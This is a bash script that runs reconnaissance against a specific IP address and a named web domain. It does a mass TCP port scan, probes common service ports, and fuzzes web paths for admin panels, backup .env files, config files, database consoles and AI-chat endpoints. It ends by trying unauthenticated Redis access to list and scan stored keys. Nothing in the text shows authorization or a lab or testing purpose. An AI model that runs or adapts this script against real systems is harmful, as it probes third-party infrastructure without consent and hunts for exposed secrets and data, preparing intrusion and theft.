#!/bin/bash
set +e
IP=145.223.18.198
echo "=== portscan 1-12000"
seq 1 12000 | xargs -P 250 -I{} bash -c "timeout 1 bash -c 'echo >/dev/tcp/$IP/{}' 2>/dev/null && echo OPEN {}" 2>/dev/null | sort -k2 -n | tr '\n' ' '
echo
echo "=== service probes on open ports"
sudo apt-get -qq install -y redis-tools netcat-openbsd >/dev/null 2>&1
for p in 22 80 443 5432 6379 8000 8003 8080 3000 5000 9000 9090 9091 5555 5672 15672 9200 27017 2375 2376; do
  timeout 3 bash -c "echo >/dev/tcp/$IP/$p" 2>/dev/null || continue
  echo "--- port $p"
  printf 'PING\r\nINFO server\r\n' | timeout 4 nc -w2 $IP $p | head -c 400 | tr -d '\r'; echo
  redis-cli -h $IP -p $p -t 3 ping 2>/dev/null
  curl -sk -m 5 -D - "http://$IP:$p/" -o /tmp/pb 2>/dev/null | head -4; head -c 150 /tmp/pb 2>/dev/null
  echo
done
echo "=== web path fuzz 443"
for p in /admin /api /api/v1 /api/v2 /metrics /debug /healthz /status /env /.env.bak /config.json /agents /assistant /chat /vanna /static/index.html /assets/index.js /favicon.ico /robots.txt /sitemap.xml /nginx_status /server-status /phpmyadmin /adminer.php /portainer /jenkins /grafana /flower /redis /db /sql /api/docs /api/openapi.json; do
  C=$(curl -sk -m 6 -o /tmp/fb -w '%{http_code} %{size_download}' "https://finora.karyadata.com$p"); echo "$p :: $C :: $(head -c 60 /tmp/fb | tr '\n' ' ')"
done
echo "=== redis (if open)"
for p in 6379 6380; do timeout 3 bash -c "echo >/dev/tcp/$IP/$p" 2>/dev/null && { echo "redis on $p:"; redis-cli -h $IP -p $p -t 4 ping; redis-cli -h $IP -p $p -t 4 info keyspace; redis-cli -h $IP -p $p -t 4 --scan --count 200 2>/dev/null | head -60; }; done
